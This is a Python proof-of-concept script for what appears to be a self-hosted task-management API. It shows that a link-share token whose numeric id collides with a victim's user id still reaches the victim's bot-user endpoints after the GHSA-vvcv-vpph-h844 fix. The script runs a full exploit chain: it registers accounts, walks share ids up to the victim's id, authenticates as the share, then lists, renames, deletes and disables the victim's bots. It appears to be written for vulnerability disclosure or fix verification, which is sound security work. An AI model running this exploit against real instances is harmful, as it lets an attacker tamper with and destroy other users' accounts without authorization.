#!/usr/bin/env python3
"""Proof: link-share principal ID collision still reaches user-owned bot-user
management (/api/v1/user/bots) after the GHSA-vvcv-vpph-h844 fix."""
import json, sys, secrets, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"

def req(method, path, token=None, body=None):
    data = None if body is None else json.dumps(body).encode()
    r = urllib.request.Request(BASE + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode(errors="replace")

def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)

def register(prefix):
    name = prefix + secrets.token_hex(4)
    pw = "Pw-" + secrets.token_hex(8)
    st, b = req("POST", "/register", body={"username": name, "password": pw, "email": name + "@example.test"})
    if st != 200:
        fail("register %s: %s %s" % (name, st, b))
    return name, pw, b["id"]

def login(name, pw):
    st, b = req("POST", "/login", body={"username": name, "password": pw})
    if st != 200:
        fail("login %s: %s %s" % (name, st, b))
    return b["token"]

def main():
    # Attacker: ordinary user with own project.
    an, ap, aid = register("atk")
    atok = login(an, ap)
    st, proj = req("PUT", "/projects", atok, {"title": "attacker project"})
    if st not in (200, 201):
        fail("create project: %s %s" % (st, proj))
    pid = proj["id"]

    def new_share():
        st, sh = req("PUT", "/projects/%d/shares" % pid, atok, {"permission": 0, "name": "s"})
        if st not in (200, 201):
            fail("create share: %s %s" % (st, sh))
        return sh

    # Pick a target user whose id is above the current share sequence.
    sh = new_share()
    tn, tp, tid = register("victim")
    tries = 0
    while tid <= sh["id"]:
        tries += 1
        if tries > 500:
            fail("could not position target id above share sequence")
        tn, tp, tid = register("victim")
    ttok = login(tn, tp)

    # Target creates a bot user it owns.
    botname = "bot-" + secrets.token_hex(5)
    st, bot = req("PUT", "/user/bots", ttok, {"username": botname, "name": "victim bot"})
    if st not in (200, 201):
        fail("target create bot: %s %s" % (st, bot))
    bot_id = bot["id"]
    print("target user id=%d owns bot id=%d (%s)" % (tid, bot_id, botname))

    # Control: attacker's normal user session must not see or touch the bot.
    st, _ = req("GET", "/user/bots/%d" % bot_id, atok)
    if st not in (403, 404):
        fail("control: attacker read target bot returned %s" % st)
    st, _ = req("DELETE", "/user/bots/%d" % bot_id, atok)
    if st not in (403, 404):
        fail("control: attacker delete target bot returned %s" % st)
    st, lst = req("GET", "/user/bots", atok)
    if st != 200 or any(b.get("id") == bot_id for b in (lst or [])):
        fail("control: attacker bot list %s %s" % (st, lst))
    # Control: the fixed /tokens path rejects link shares.
    print("control OK: attacker user cannot read/delete target bot")

    # Walk the link-share sequence up to the target's user id.
    n = 0
    while sh["id"] < tid:
        sh = new_share()
        n += 1
        if n > 1000:
            fail("share walk too long")
    if sh["id"] != tid:
        fail("share id overshot target id")
    st, auth = req("POST", "/shares/%s/auth" % sh["hash"], body={})
    if st != 200:
        fail("share auth: %s %s" % (st, auth))
    ltok = auth["token"]
    print("link share id=%d collides with target user id=%d" % (sh["id"], tid))

    # Fixed path still holds: link share cannot touch /tokens.
    st, _ = req("GET", "/tokens", ltok)
    print("link share GET /tokens -> %s (fixed path)" % st)
    if st == 200:
        print("note: /tokens also accepted the link share")

    # Gap: link share acts as the target on bot-user management.
    st, lst = req("GET", "/user/bots", ltok)
    listed = st == 200 and any(b.get("id") == bot_id for b in (lst or []))
    print("link share GET /user/bots -> %s, target bot listed: %s" % (st, listed))
    st_upd, upd = req("POST", "/user/bots/%d" % bot_id, ltok, {"name": "renamed by link share"})
    print("link share POST /user/bots/%d (rename) -> %s" % (bot_id, st_upd))
    st_t, tv = req("GET", "/user/bots/%d" % bot_id, ttok)
    modified = st_upd == 200 and st_t == 200 and tv.get("name") == "renamed by link share"
    print("target reads own bot: %s name=%r" % (st_t, tv.get("name") if isinstance(tv, dict) else tv))
    st_del, _ = req("DELETE", "/user/bots/%d" % bot_id, ltok)
    st_after, _ = req("GET", "/user/bots/%d" % bot_id, ttok)
    st_lst, tl = req("GET", "/user/bots", ttok)
    deleted = st_del == 200 and st_after in (403, 404) and not any(b.get("id") == bot_id for b in (tl or []))
    print("link share DELETE /user/bots/%d -> %s; target then reads bot -> %s" % (bot_id, st_del, st_after))

    # Second bot: link share disables it.
    st, bot2 = req("PUT", "/user/bots", ttok, {"username": "bot-" + secrets.token_hex(5), "name": "victim bot 2"})
    if st not in (200, 201):
        fail("target create bot2: %s %s" % (st, bot2))
    st_dis, _ = req("POST", "/user/bots/%d" % bot2["id"], ltok, {"name": "victim bot 2", "status": 2})
    st_l2, tl2 = req("GET", "/user/bots", ttok)
    disabled = st_dis == 200 and any(b.get("id") == bot2["id"] and b.get("status") == 2 for b in (tl2 or []))
    print("link share disables bot id=%d -> %s; target list shows status=2: %s" % (bot2["id"], st_dis, disabled))

    if listed and modified and deleted and disabled:
        print("PROOF: OK")
        sys.exit(0)
    fail("gap not shown (listed=%s modified=%s deleted=%s disabled=%s)" % (listed, modified, deleted, disabled))

main()
